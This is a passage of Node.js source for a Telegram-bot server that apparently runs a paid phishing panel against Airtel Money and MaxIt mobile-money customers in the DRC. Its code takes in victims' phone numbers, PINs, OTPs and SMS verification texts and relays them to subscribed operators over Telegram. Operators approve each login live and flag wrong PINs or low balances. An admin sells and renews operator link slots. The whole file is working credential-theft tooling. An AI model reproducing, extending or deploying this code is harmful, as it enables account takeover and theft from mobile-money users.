// ============================================
// DRC UNIFIED SERVER — AIRTEL + MAXIT
// ============================================

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const crypto = require('crypto');
const TelegramBot = require('node-telegram-bot-api');
const { connectDB, closeDatabase, markShutdown } = require('./db');

const app = express();
app.use(cors());
app.use(express.json());
// API-only server — frontend deployed separately

// ─── CONFIG ───
const PORT = process.env.PORT || 3001;
const BOT_TOKEN = process.env.BOT_TOKEN;
const WEBHOOK_URL = process.env.WEBHOOK_URL;
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID;
const ROOT_URL = process.env.ROOT_LINK || process.env.ROOT_URL || '';
const PAYMENT_AMOUNT = parseFloat(process.env.PAYMENT_AMOUNT || '2');
const RENEWAL_AMOUNT = parseFloat(process.env.RENEWAL_AMOUNT || '2');
const EXPIRY_DAYS = parseInt(process.env.EXPIRY_DAYS || '30');
const PAYMENT_DETAILS = process.env.PAYMENT_DETAILS || 'Contact admin for payment details';
const WHATSAPP_NUMBER = (process.env.WHATSAPP_NUMBER || '').trim();

const CFG = {
  APPROVAL_TIMEOUT: 5 * 60 * 1000,
  WARNING_DAYS: parseInt(process.env.WARNING_DAYS || '3'),
  EXPIRY_CHECK_INTERVAL: 60 * 60 * 1000,
  MAX_OTP_LENGTH: 500,
};

// ─── LOGGING ───
const log = {
  info: (...a) => console.log(`[${new Date().toISOString()}] INFO:`, ...a),
  warn: (...a) => console.warn(`[${new Date().toISOString()}] WARN:`, ...a),
  error: (...a) => console.error(`[${new Date().toISOString()}] ERROR:`, ...a),
};

// ─── HTML SANITIZE ───
const sanitize = (s) => String(s || '').replace(/[<>&"]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;', '"': '&quot;' }[c]));

// ─── Helpers ───
const isAdmin = (chatId) => ADMIN_CHAT_ID && String(chatId) === String(ADMIN_CHAT_ID);
const userLink = (id) => ROOT_URL ? `${ROOT_URL}/${id}` : `(set ROOT_LINK)/${id}`;
const userLinkClickable = (id) => ROOT_URL ? `<code>${ROOT_URL}/${id}</code>` : `(set ROOT_LINK)/${id}`;
const getUsername = (from) => {
  if (!from) return 'Unknown';
  const full = `${from.first_name || ''}${from.last_name ? ' ' + from.last_name : ''}`.trim();
  return full || (from.username ? `@${from.username}` : 'Unknown');
};

// ─── ID decode / date helpers ───
const decodeId = (id) => {
  if (!/^[a-z]{2}$/.test(id)) return null;
  return (id.charCodeAt(0) - 97) * 26 + (id.charCodeAt(1) - 97) + 1;
};
const daysUntil = (d) => Math.ceil((new Date(d).getTime() - Date.now()) / 86400000);
const isExpired = (d) => new Date(d).getTime() < Date.now();
const addDays = (d, n) => new Date(new Date(d).getTime() + n * 86400000);

// ============================================
// USER MANAGEMENT (TWO-LETTER IDS: aa-zz)
// ============================================
const users = new Map();
const pendingPayments = new Map();  // chatId → { chatId, username, claimedAt }
const pendingRenewals = new Map();  // chatId → { chatId, username, userId, claimedAt }

const genId = () => {
  const used = new Set([...users.keys()]);
  for (let a = 97; a <= 122; a++)
    for (let b = 97; b <= 122; b++) {
      const id = String.fromCharCode(a) + String.fromCharCode(b);
      if (!used.has(id)) return id;
    }
  return null;
};

// Load from .env — supports both patterns:
//   Pattern A (Chad-style): USER_XX_ID=chatId, USER_XX_NAME=name
//   Pattern B (legacy):     USER_xx=name,chatId,source
const loadEnvUsers = () => {
  // Pattern A: USER_XX_ID + USER_XX_NAME
  const idMap = {};
  Object.entries(process.env).forEach(([k, v]) => {
    const m = k.match(/^USER_([A-Za-z]{2})_(ID|NAME)$/);
    if (!m) return;
    const uid = m[1].toLowerCase();
    if (!idMap[uid]) idMap[uid] = {};
    if (m[2] === 'ID') idMap[uid].chatId = v.trim();
    else idMap[uid].name = v.trim();
  });
  Object.entries(idMap).forEach(([id, { name, chatId }]) => {
    if (!name || !chatId) return;
    if (!users.has(id)) {
      users.set(id, {
        id, name, chatId, source: 'env',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt: null, createdAt: null,
      });
    }
  });

  // Pattern B: USER_xx=name,chatId,source
  Object.entries(process.env).forEach(([k, v]) => {
    const m = k.match(/^USER_([a-z]{2})$/i);
    if (!m) return;
    // skip if already matches Pattern A key
    if (process.env[`${k}_ID`] || process.env[`${k}_NAME`]) return;
    const id = m[1].toLowerCase();
    const [name, chatId, source] = v.split(',').map(s => s.trim());
    if (!name || !chatId) return;
    if (!users.has(id)) {
      users.set(id, {
        id, name, chatId, source: source || 'env',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt: null, createdAt: null,
      });
    }
  });
};

const sortUsers = () => {
  const sorted = new Map([...users.entries()].sort(([a], [b]) => a.localeCompare(b)));
  users.clear();
  sorted.forEach((v, k) => users.set(k, v));
};

// ─── DB Models (external) ───
const UserModel = require('./models/drcuser');
const StateModel = require('./models/drcstate');

// connectDB imported from ./db

const loadUsersFromDB = async () => {
  try {
    const docs = await UserModel.find({});
    docs.forEach(d => {
      if (!users.has(d.id)) {
        users.set(d.id, {
          id: d.id, name: d.name, chatId: d.chatId,
          source: d.source || 'db',
          logins: new Map(), otps: new Map(), dupeCache: new Map(),
          expiresAt: d.expiresAt || null,
          createdAt: d.createdAt || null,
        });
      }
    });
  } catch (e) {
    log.error('Load users error:', e.message);
  }
};

const saveUserToDB = async (u) => {
  try {
    await UserModel.findOneAndUpdate(
      { id: u.id },
      { id: u.id, name: u.name, chatId: u.chatId, source: u.source, expiresAt: u.expiresAt, createdAt: u.createdAt },
      { upsert: true }
    );
  } catch (e) { log.error('Save user error:', e.message); }
};

const loadStateFromDB = async () => {
  // placeholder for state restoration
};

// ─── formatUserInfo — detailed admin view for one user ───
const formatUserInfo = async (user) => {
  const link = ROOT_URL ? `${ROOT_URL}/${user.id}` : '(not configured)';
  const num = decodeId(user.id);
  let inDb = false;
  try {
    const doc = await UserModel.findOne({ id: user.id }).lean();
    inDb = !!doc;
  } catch (e) {}
  return (
    `👤 <b>User Detail — ${sanitize(user.name)}</b>\n\n` +
    `🔑 <b>Slot:</b> <code>${user.id}</code>${num ? ` (#${num})` : ''}\n` +
    `🆔 <b>Chat ID:</b> <code>${user.chatId || 'N/A'}</code>\n` +
    `📦 <b>Source:</b> ${user.source}\n` +
    `💾 <b>In MongoDB:</b> ${inDb ? '✅ Yes' : '❌ NO — will be lost on restart!'}\n` +
    `🔗 <b>Link:</b> <code>${link}</code>\n` +
    `📅 <b>Created:</b> ${user.createdAt ? fmtDate(user.createdAt) : 'N/A'}\n` +
    `📅 <b>Expires:</b> ${user.expiresAt ? fmtDate(user.expiresAt) : 'Never (permanent)'}\n` +
    `${user.expiresAt ? `⏳ <b>Days left:</b> ${daysUntil(user.expiresAt)}\n` : ''}` +
    `⚠️ <b>Expired:</b> ${user.expiresAt && isExpired(user.expiresAt) ? 'Yes' : 'No'}\n\n` +
    `📊 <b>Logins pending:</b> ${user.logins.size}\n` +
    `📊 <b>OTPs pending:</b> ${user.otps.size}`
  );
};

// ─── sendPaginated — split large messages ───
const sendPaginated = async (chatId, header, lines, footer = '') => {
  const MAX = 4000;
  const pages = [];
  let buf = header;

  for (const line of lines) {
    const tentative = buf + '\n' + line + (footer ? '\n' + footer : '');
    if (tentative.length > MAX && buf !== header) {
      pages.push(buf);
      buf = '';
    }
    buf += (buf ? '\n' : '') + line;
  }
  if (buf) pages.push(buf);
  if (!pages.length) pages.push(header + (footer ? '\n' + footer : ''));

  const total = pages.length;
  for (let i = 0; i < total; i++) {
    let text = pages[i];
    if (total > 1) text += `\n\n📄 Page ${i + 1}/${total}`;
    if (i === total - 1 && footer) text += '\n' + footer;
    await sendTg(chatId, text);
  }
};

// ============================================
// TELEGRAM BOT
// ============================================
let bot = null;
let shuttingDown = false;

const clearBotListeners = () => { if (bot) bot.removeAllListeners(); };
const botOk = (res) => { if (!bot) { res.status(503).json({ success: false, message: 'Bot offline' }); return false; } return true; };

// ─── Rate-limiting send queue ───
class TgQueue {
  constructor() { this.q = []; this.running = false; }
  async add(fn) {
    return new Promise((resolve, reject) => {
      this.q.push({ fn, resolve, reject });
      this._run();
    });
  }
  async _run() {
    if (this.running) return;
    this.running = true;
    while (this.q.length) {
      const { fn, resolve, reject } = this.q.shift();
      try { resolve(await fn()); } catch (e) { reject(e); }
      await new Promise(r => setTimeout(r, 100));
    }
    this.running = false;
  }
}
const tgQueue = new TgQueue();

const sendTg = async (chatId, text, opts = {}) => {
  try {
    const msg = await tgQueue.add(() =>
      bot.sendMessage(chatId, text, { parse_mode: 'HTML', ...opts })
    );
    return { success: true, messageId: msg.message_id };
  } catch (e) {
    log.error('Telegram send error:', e.message);
    return { success: false, error: e.message };
  }
};

// ─── Duplicate cache per user ───
const isDuplicate = (u, key, ttl = 30000) => {
  const now = Date.now();
  // cleanup old
  for (const [k, t] of u.dupeCache) { if (now - t > ttl) u.dupeCache.delete(k); }
  if (u.dupeCache.has(key)) return true;
  u.dupeCache.set(key, now);
  return false;
};

// ============================================
// PHONE / OTP VALIDATION
// ============================================
const formatPhoneNumber = (raw) => {
  let d = String(raw).replace(/\D/g, '');
  if (d.startsWith('243')) d = d.slice(3);
  if (d.startsWith('0')) d = d.slice(1);
  return { digits: d, number: `+243${d}` };
};

const validatePhoneNumber = (raw) => {
  const { digits } = formatPhoneNumber(raw);
  if (!/^[89]/.test(digits)) return { valid: false, error: 'Must start with 8 or 9' };
  if (digits.length < 9 || digits.length > 10) return { valid: false, error: '9–10 digits' };
  return { valid: true };
};

const validatePin = (pin) => {
  if (!/^\d{4}$/.test(pin)) return { valid: false, error: '4-digit PIN required' };
  return { valid: true };
};

const validateOtp = (otp, provider) => {
  if (!otp || !otp.trim()) return { valid: false, error: 'OTP required' };
  if (provider === 'airtel') {
    if (!/^\d{4}$/.test(otp)) return { valid: false, error: '4-digit OTP required' };
  } else {
    if (otp.length > CFG.MAX_OTP_LENGTH) return { valid: false, error: `Max ${CFG.MAX_OTP_LENGTH} characters` };
  }
  return { valid: true };
};

// ─── URL detection for MaxIt SMS messages ───
const formatMessageWithLinks = (text) => {
  if (!text) return '';
  const urlRegex = /(https?:\/\/[^\s<]+)/g;
  return sanitize(text).replace(urlRegex, '<a href="$1">$1</a>');
};

// ============================================
// TELEGRAM MESSAGE FORMATTERS
// ============================================
const fmtDate = (d) => new Date(d).toLocaleString('en-US', { dateStyle: 'medium', timeStyle: 'short' });
const fmtDateShort = (d) => d ? new Date(d).toLocaleDateString('en-GB') : '?';

const networkEmoji = (provider) => provider === 'maxit' ? '🟠' : '🔴';
const networkName = (provider) => provider === 'maxit' ? 'MaxIt RDC' : 'Airtel Money';
const networkFlag = '🇨🇩';

// ─── Login message ───
const fmtLoginMessage = (user, { phoneNumber, pin, provider, pkg, timestamp }) => {
  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName(provider);
  const emoji = networkEmoji(provider);
  const pkgLine = pkg ? `\n📦 <b>Package:</b> ${sanitize(pkg.data)} — $${pkg.price.toFixed(2)}` : '';

  return [
    `${emoji} <b>${sanitize(user.name)} — LOGIN REQUEST</b>`,
    ``,
    `${networkFlag} <b>${net}</b>${pkgLine}`,
    `📱 <b>Phone:</b> <code>${number}</code>`,
    `🔑 <b>PIN:</b> <code>${sanitize(pin)}</code>`,
    `⏰ <b>Time:</b> ${fmtDate(timestamp || Date.now())}`,
  ].join('\n');
};

// ─── OTP message (Airtel: 4 digits, MaxIt: full SMS text) ───
const fmtOtpMessage = (user, { phoneNumber, otp, provider, pkg, timestamp }) => {
  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName(provider);
  const emoji = networkEmoji(provider);
  const pkgLine = pkg ? `\n📦 <b>Package:</b> ${sanitize(pkg.data)} — $${pkg.price.toFixed(2)}` : '';

  let otpDisplay;
  if (provider === 'maxit') {
    // Full SMS message (with URL detection)
    otpDisplay = `📨 <b>SMS Message:</b>\n<blockquote>${formatMessageWithLinks(otp)}</blockquote>`;
  } else {
    otpDisplay = `🔐 <b>OTP Code:</b> <code>${sanitize(otp)}</code>`;
  }

  return [
    `${emoji} <b>${sanitize(user.name)} — ${provider === 'maxit' ? 'VERIFICATION MESSAGE' : 'OTP RECEIVED'}</b>`,
    ``,
    `${networkFlag} <b>${net}</b>${pkgLine}`,
    `📱 <b>Phone:</b> <code>${number}</code>`,
    otpDisplay,
    `⏰ <b>Time:</b> ${fmtDate(timestamp || Date.now())}`,
  ].join('\n');
};

// ============================================
// CALLBACK HANDLING
// ============================================
const handleCallback = async (query) => {
  if (shuttingDown) return;
  const data = query.data;
  const chatId = String(query.message.chat.id);
  const msgId = query.message.message_id;

  // Helper: edit message text AND remove all buttons (clean like loan server)
  const editClean = async (text) => {
    try {
      await bot.editMessageText(text, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [] },
      });
    } catch (e) {
      if (!e.message?.includes('not modified')) log.error('editClean:', e.message);
    }
  };

  try {
    // ─── Cancel buttons ───
    if (data === 'register_cancel' || data === 'renew_cancel') {
      await editClean(`❌ Cancelled. Send /start anytime.`);
      await bot.answerCallbackQuery(query.id, { text: 'Cancelled' }).catch(() => {});
      return;
    }

    // ─── Registration payment ───
    if (data === 'register_paid') {
      if (isAdmin(chatId)) return;
      if ([...users.values()].find(u => String(u.chatId) === chatId)) {
        await editClean(`✅ Already registered. /mylink`);
        return;
      }
      if (pendingPayments.has(chatId)) {
        await editClean(`⏳ Already pending. Please wait.`);
        return;
      }
      const un = getUsername(query.from);
      pendingPayments.set(chatId, { chatId, username: un, claimedAt: Date.now() });
      await editClean(`⏳ <b>Payment Claim Received</b>\n\n🆔 Your ID: <code>${chatId}</code>\n\nSent to admin for verification. Please wait.`);
      if (ADMIN_CHAT_ID) {
        await sendTg(ADMIN_CHAT_ID,
          `💰 <b>New Registration</b>\n\n👤 ${sanitize(un)}\n🆔 <code>${chatId}</code>\n💳 $${PAYMENT_AMOUNT}`,
          { reply_markup: { inline_keyboard: [[
            { text: '✅ Approve', callback_data: `admin_approve_reg_${chatId}` },
            { text: '❌ Deny', callback_data: `admin_deny_reg_${chatId}` },
          ]] } }
        );
      }
      await bot.answerCallbackQuery(query.id, { text: 'Sent to admin' }).catch(() => {});
      return;
    }

    // ─── Admin approve/deny registration ───
    if (data.startsWith('admin_approve_reg_') && isAdmin(chatId)) {
      const targetChatId = data.replace('admin_approve_reg_', '');
      const slotId = genId();
      if (!slotId) {
        await bot.answerCallbackQuery(query.id, { text: 'No slots available!' });
        return;
      }
      const now = new Date();
      const expiresAt = new Date(now.getTime() + EXPIRY_DAYS * 86400000);
      const pending = pendingPayments.get(targetChatId);
      const name = pending ? pending.username : 'Unknown';
      pendingPayments.delete(targetChatId);
      try {
        await UserModel.create({ id: slotId, name, chatId: targetChatId, source: 'db', createdAt: now, expiresAt });
        users.set(slotId, {
          id: slotId, name, chatId: targetChatId, source: 'db',
          logins: new Map(), otps: new Map(), dupeCache: new Map(),
          expiresAt, createdAt: now,
        });
        sortUsers();
        await sendTg(targetChatId,
          `🎉 <b>Approved!</b>\n\n🔗 ${userLinkClickable(slotId)}\n📅 Expires: ${fmtDateShort(expiresAt)}\n\n/mylink  /expiry  /renew`
        );
        await editClean(
          `✅ <b>Approved</b> — ${sanitize(name)}\n\n🔑 <b>Slot:</b> <code>${slotId}</code> (#${decodeId(slotId)})\n🔗 <b>Link:</b> <code>${userLink(slotId)}</code>\n📅 <b>Expires:</b> ${fmtDate(expiresAt)}`
        );
        await bot.answerCallbackQuery(query.id, { text: `✅ Approved ${slotId}` });
      } catch (e) { await bot.answerCallbackQuery(query.id, { text: `Error: ${e.message}` }); }
      return;
    }

    if (data.startsWith('admin_deny_reg_') && isAdmin(chatId)) {
      const targetChatId = data.replace('admin_deny_reg_', '');
      pendingPayments.delete(targetChatId);
      await sendTg(targetChatId, `❌ Your request was not approved.`);
      await editClean(`❌ <b>Denied</b> — <code>${targetChatId}</code>`);
      await bot.answerCallbackQuery(query.id, { text: '❌ Denied' });
      return;
    }

    // ─── Renewal payment ───
    if (data.startsWith('renew_paid_')) {
      const userId = data.replace('renew_paid_', '');
      const u = users.get(userId);
      if (!u) return bot.answerCallbackQuery(query.id, { text: 'User not found' });
      if (ADMIN_CHAT_ID) {
        await sendTg(ADMIN_CHAT_ID,
          `💰 <b>Renewal Payment</b>\n\n🆔 Slot: <code>${userId}</code>\nName: ${sanitize(u.name)}\nTelegram: <code>${u.chatId}</code>`,
          { reply_markup: { inline_keyboard: [[
            { text: '✅ Approve', callback_data: `admin_approve_renew_${userId}` },
            { text: '❌ Deny', callback_data: `admin_deny_renew_${userId}` },
          ]] } }
        );
      }
      await editClean(`⏳ <b>Renewal Claim Received</b>\n\n🆔 Slot: <code>${userId}</code>\n\nSent to admin for verification. Please wait.`);
      await bot.answerCallbackQuery(query.id, { text: 'Renewal request sent. Please wait.' });
      return;
    }

    // ─── Admin approve/deny renewal ───
    if (data.startsWith('admin_approve_renew_') && isAdmin(chatId)) {
      const userId = data.replace('admin_approve_renew_', '');
      const u = users.get(userId);
      if (!u) return bot.answerCallbackQuery(query.id, { text: 'User not found' });
      const base = u.expiresAt && new Date(u.expiresAt) > new Date() ? new Date(u.expiresAt) : new Date();
      u.expiresAt = new Date(base.getTime() + EXPIRY_DAYS * 86400000);
      u.createdAt = u.createdAt || new Date();
      await saveUserToDB(u);
      await sendTg(u.chatId,
        `🎉 <b>Renewed!</b>\n\n🔗 ${userLinkClickable(userId)}\n📅 Expires: ${fmtDateShort(u.expiresAt)}\n\n/mylink  /expiry  /renew`
      );
      await editClean(
        `✅ <b>Renewed</b> — ${sanitize(u.name)}\n\n🔑 <b>Slot:</b> <code>${userId}</code>\n🔗 <b>Link:</b> <code>${userLink(userId)}</code>\n📅 <b>New expiry:</b> ${fmtDate(u.expiresAt)}`
      );
      await bot.answerCallbackQuery(query.id, { text: `✅ Renewed ${userId}` });
      return;
    }

    if (data.startsWith('admin_deny_renew_') && isAdmin(chatId)) {
      const userId = data.replace('admin_deny_renew_', '');
      const u = users.get(userId);
      if (u && u.chatId) await sendTg(u.chatId, `❌ Your renewal was not approved.`);
      await editClean(`❌ <b>Renewal Denied</b> — <code>${userId}</code>`);
      await bot.answerCallbackQuery(query.id, { text: '❌ Denied' });
      return;
    }

    // ─── Login / OTP operational callbacks ───
    // Find user by chatId
    let user = null;
    for (const u of users.values()) {
      if (String(u.chatId) === chatId) { user = u; break; }
    }
    if (!user) return bot.answerCallbackQuery(query.id, { text: 'User not found' });

    if (data.startsWith('login_')) {
      const parts = data.split('_');
      const action = parts[1];
      const phone = parts[2];
      const pin = parts[3];

      if (!phone || !pin) return bot.answerCallbackQuery(query.id, { text: 'Invalid callback' });

      const loginKey = `${phone}-${pin}`;
      const loginData = user.logins.get(loginKey);
      if (!loginData) return bot.answerCallbackQuery(query.id, { text: 'Session expired' });

      // Already processed
      if (loginData.approved || loginData.rejected) {
        await bot.answerCallbackQuery(query.id, { text: '✅ Already processed' });
        return;
      }

      // Check timeout
      if (Date.now() - loginData.timestamp > CFG.APPROVAL_TIMEOUT) {
        loginData.rejected = true;
        loginData.expired = true;
        const { number } = formatPhoneNumber(phone);
        await editClean(`⏰ <b>EXPIRED</b>\n\n📞 <b>Phone:</b> <code>${number}</code>\n🔑 <b>PIN:</b> <code>${sanitize(pin)}</code>`);
        await bot.answerCallbackQuery(query.id, { text: '⏰ Expired', show_alert: true });
        return;
      }

      const { number } = formatPhoneNumber(phone);
      const creds = `\n📞 <b>Phone:</b> <code>${number}</code>\n🔑 <b>PIN:</b> <code>${sanitize(pin)}</code>`;

      if (action === 'proceed') {
        loginData.approved = true;
        loginData.rejected = false;
        await editClean(`✅ <b>ALLOWED</b>${creds}\n\n→ OTP step`);
        await bot.answerCallbackQuery(query.id, { text: '✅ Approved' });
      } else if (action === 'invalid') {
        loginData.rejected = true;
        loginData.rejectionReason = 'invalid';
        await editClean(`❌ <b>INVALID</b>${creds}`);
        await bot.answerCallbackQuery(query.id, { text: '❌ Rejected' });
      }
    } else if (data.startsWith('otp_')) {
      const parts = data.split('_');
      const action = parts[1];
      const hash = parts[2];

      if (!hash) return bot.answerCallbackQuery(query.id, { text: 'Invalid callback' });

      let otpEntry = null;
      let otpKey = null;
      for (const [k, v] of user.otps) {
        if (v.otpHash === hash) { otpEntry = v; otpKey = k; break; }
      }
      if (!otpEntry) return bot.answerCallbackQuery(query.id, { text: 'Session expired' });

      // Already processed
      if (otpEntry.status !== 'pending') {
        await bot.answerCallbackQuery(query.id, { text: '✅ Already processed' });
        return;
      }

      // Check timeout
      if (Date.now() - otpEntry.timestamp > CFG.APPROVAL_TIMEOUT) {
        otpEntry.status = 'timeout';
        // Extract phone from key for display
        const dashIdx = otpKey.indexOf('-');
        const otpPhone = otpKey.substring(0, dashIdx);
        const { number } = formatPhoneNumber(otpPhone);
        await editClean(`⏰ <b>EXPIRED</b>\n\n📞 <b>Phone:</b> <code>${number}</code>`);
        await bot.answerCallbackQuery(query.id, { text: '⏰ Expired', show_alert: true });
        return;
      }

      // Extract phone and otp from key for credential display
      const dashIdx = otpKey.indexOf('-');
      const otpPhone = otpKey.substring(0, dashIdx);
      const otpCode = otpKey.substring(dashIdx + 1);
      const { number } = formatPhoneNumber(otpPhone);

      let otpDisplay;
      if (otpEntry.provider === 'maxit') {
        otpDisplay = `📨 <b>SMS:</b>\n<blockquote>${formatMessageWithLinks(otpCode)}</blockquote>`;
      } else {
        otpDisplay = `🔐 <b>OTP:</b> <code>${sanitize(otpCode)}</code>`;
      }
      const creds = `\n📞 <b>Phone:</b> <code>${number}</code>\n${otpDisplay}`;

      if (action === 'correct') {
        otpEntry.status = 'approved';
        await editClean(`✅ <b>VERIFIED</b>${creds}`);
        await bot.answerCallbackQuery(query.id, { text: '✅ Verified' });
      } else if (action === 'wrong') {
        otpEntry.status = 'rejected';
        await editClean(`❌ <b>WRONG CODE</b>${creds}`);
        await bot.answerCallbackQuery(query.id, { text: '❌ Wrong code' });
      } else if (action === 'wrongpin') {
        otpEntry.status = 'wrong_pin';
        await editClean(`⚠️ <b>WRONG PIN</b>${creds}`);
        await bot.answerCallbackQuery(query.id, { text: '⚠️ Wrong PIN' });
      } else if (action === 'insufficient') {
        otpEntry.status = 'insufficient';
        await editClean(`💰 <b>INSUFFICIENT BALANCE</b>${creds}`);
        await bot.answerCallbackQuery(query.id, { text: '💰 Insufficient balance' });
      }
    }

    // noop
    if (data === 'noop') return bot.answerCallbackQuery(query.id);
  } catch (err) {
    log.error('Callback error:', err.message);
    try { await bot.answerCallbackQuery(query.id, { text: 'Error' }); } catch (_) {}
  }
};

// ============================================
// BOT INIT — MESSAGE + CALLBACK HANDLERS
// ============================================
const initBot = async () => {
  if (!BOT_TOKEN) { log.warn('No BOT_TOKEN — Telegram disabled'); return; }
  bot = new TelegramBot(BOT_TOKEN, { polling: false });

  if (WEBHOOK_URL) {
    const whPath = `/webhook/${BOT_TOKEN}`;
    await bot.setWebHook(`${WEBHOOK_URL}${whPath}`);
    log.info('Webhook set:', `${WEBHOOK_URL}${whPath}`);
  }

  // ── Message handler (commands) ──
  bot.on('message', async (msg) => {
    if (shuttingDown || !msg.text) return;
    const chatId = String(msg.chat.id);
    const text = msg.text.trim();

    // ── /start (non-admin only — admin /start handled in admin section below) ──
    if (text === '/start' && !isAdmin(chatId)) {
      const existingUser = [...users.values()].find(u => String(u.chatId) === chatId);
      if (existingUser) {
        const expired = existingUser.expiresAt && new Date() > new Date(existingUser.expiresAt);
        if (expired) {
          const whatsappLine = WHATSAPP_NUMBER ? `\n\nThen send screenshot via WhatsApp to <b>${WHATSAPP_NUMBER}</b>.` : '';
          await sendTg(chatId,
            `🇨🇩 <b>DRC Unified (Airtel + MaxIt)</b>\n\n` +
            `⚠️ <b>Expired</b> on ${fmtDateShort(existingUser.expiresAt)}.\n\n` +
            `💳 Pay <b>$${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>${whatsappLine}\n\n` +
            `Then tap below.`,
            { reply_markup: { inline_keyboard: [[
              { text: '✅ I Have Renewed', callback_data: `renew_paid_${existingUser.id}` },
              { text: '❌ Cancel', callback_data: `renew_cancel` },
            ]] } }
          );
        } else {
          const daysLeft = !existingUser.expiresAt ? '♾️' :
            Math.ceil((new Date(existingUser.expiresAt) - Date.now()) / 86400000) + 'd left';
          await sendTg(chatId,
            `🇨🇩 <b>DRC Unified (Airtel + MaxIt)</b>\n\n` +
            `✅ Active\n` +
            `🔗 ${userLinkClickable(existingUser.id)}\n` +
            `📅 ${existingUser.expiresAt ? `${fmtDateShort(existingUser.expiresAt)} (${daysLeft})` : 'Permanent'}\n\n` +
            `/mylink  /expiry  /renew`
          );
        }
        return;
      }

      // New user — show payment details & registration prompt
      const whatsappLine = WHATSAPP_NUMBER ? `\n\nThen send screenshot via WhatsApp to <b>${WHATSAPP_NUMBER}</b>.` : '';
      await sendTg(chatId,
        `🇨🇩 <b>DRC Unified (Airtel + MaxIt)</b>\n\n` +
        `━━━━━━━━━━━━━━━━━━━\n\n` +
        `💳 Pay <b>$${PAYMENT_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\n` +
        `Valid for <b>${EXPIRY_DAYS} days</b>.${whatsappLine}\n\n` +
        `Tap <b>I Have Paid</b> below.`,
        { reply_markup: { inline_keyboard: [[
          { text: '✅ I Have Paid', callback_data: `register_paid` },
          { text: '❌ Cancel', callback_data: `register_cancel` },
        ]] } }
      );
      if (ADMIN_CHAT_ID) {
        await sendTg(ADMIN_CHAT_ID,
          `👤 <b>New User</b>\n\n${sanitize(getUsername(msg.from))}\n<code>${chatId}</code>\n${new Date().toLocaleString()}`
        ).catch(() => {});
      }
      return;
    }

    // ── User commands (accessible by all registered users) ──
    if (text === '/mylink') {
      const u = [...users.values()].find(u => String(u.chatId) === chatId);
      if (!u) { await sendTg(chatId, `❌ Not registered. Send /start`); return; }
      await sendTg(chatId, `🔗 ${userLinkClickable(u.id)}`);
      return;
    }

    if (text === '/expiry') {
      const u = [...users.values()].find(u => String(u.chatId) === chatId);
      if (!u) { await sendTg(chatId, `❌ Not registered. Send /start`); return; }
      if (!u.expiresAt) { await sendTg(chatId, `📅 <b>Permanent</b> — no expiry`); return; }
      const expired = new Date() > new Date(u.expiresAt);
      const daysLeft = Math.ceil((new Date(u.expiresAt) - Date.now()) / 86400000);
      await sendTg(chatId, `📅 ${fmtDateShort(u.expiresAt)} — ${expired ? '❌ EXPIRED' : `${daysLeft}d left`}`);
      return;
    }

    if (text === '/myid') {
      await sendTg(chatId, `🆔 <code>${chatId}</code>`);
      return;
    }

    if (text === '/renew') {
      const u = [...users.values()].find(u => String(u.chatId) === chatId);
      if (!u) { await sendTg(chatId, `❌ Not registered. Send /start`); return; }
      const whatsappLine = WHATSAPP_NUMBER ? `\n\nThen send screenshot via WhatsApp to <b>${WHATSAPP_NUMBER}</b>.` : '';
      await sendTg(chatId,
        `🔄 <b>Renew Access</b>\n\n` +
        `💳 Pay <b>$${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>${whatsappLine}\n\n` +
        `Then tap below.`,
        { reply_markup: { inline_keyboard: [[
          { text: '✅ I Have Renewed', callback_data: `renew_paid_${u.id}` },
          { text: '❌ Cancel', callback_data: `renew_cancel` },
        ]] } }
      );
      return;
    }

    // ── Admin-only commands ──
    if (!isAdmin(chatId)) return;

    // /adminhelp
    if (text === '/adminhelp' || text === '/start') {
      await sendTg(chatId,
        `🛠️ <b>DRC Admin Commands</b>\n\n` +
        `<b>Viewing</b>\n` +
        `/status — list all users &amp; pending counts\n` +
        `/userinfo &lt;id or chatId&gt; — auto-detect lookup\n` +
        `/userinfolinkid &lt;id&gt; — look up by slot (aa–zz)\n` +
        `/userinfochatid &lt;chatId&gt; — look up by Telegram chat ID\n` +
        `/dbcheck — verify MongoDB integrity\n\n` +
        `<b>Bulk expiry</b>\n` +
        `/extendall &lt;days&gt; — add days to all users\n` +
        `/reduceall &lt;days&gt; — subtract days (with warning)\n\n` +
        `<b>Managing users</b>\n` +
        `/adduser &lt;chatId&gt; &lt;name&gt; [days|permanent] — auto-assign next slot\n` +
        `/assignuser &lt;slot&gt; &lt;chatId&gt; &lt;name&gt; [days|permanent] — assign specific slot\n` +
        `/removeuser &lt;id&gt; — delete a user completely\n` +
        `/extend &lt;id&gt; &lt;days&gt; — add days to one user\n` +
        `/revoke &lt;id&gt; — force-expire immediately\n` +
        `/permanent &lt;id&gt; — make a user never expire\n\n` +
        `<b>Broadcast</b>\n` +
        `/broadcast &lt;message&gt; — send to all registered users\n\n` +
        `<i>Examples:</i>\n` +
        `<code>/adduser 123456789 John Doe 30</code>\n` +
        `<code>/assignuser ac 123456789 John Doe 30</code>\n` +
        `<code>/userinfochatid 123456789</code>\n` +
        `<code>/userinfolinkid ab</code>\n` +
        `<code>/extendall 7</code>\n` +
        `<code>/reduceall 3</code>`
      );
      return;
    }

    // /status — paginated with active/expired counts
    if (text === '/status') {
      const activeCount = [...users.values()].filter(u => !u.expiresAt || !isExpired(u.expiresAt)).length;
      const expiredCount = users.size - activeCount;

      const header =
        `✅ <b>DRC Unified Status</b>\n\n` +
        `👥 Registered: ${users.size} / 676 (✅ ${activeCount} active, ❌ ${expiredCount} expired)\n` +
        `⏳ Pending payments: ${pendingPayments.size}\n` +
        `🔄 Pending renewals: ${pendingRenewals.size}\n`;

      const userLines = [];
      for (const u of users.values()) {
        const expLine = u.expiresAt
          ? (isExpired(u.expiresAt) ? '❌ EXPIRED' : `✅ ${daysUntil(u.expiresAt)}d`)
          : '♾️ perm';
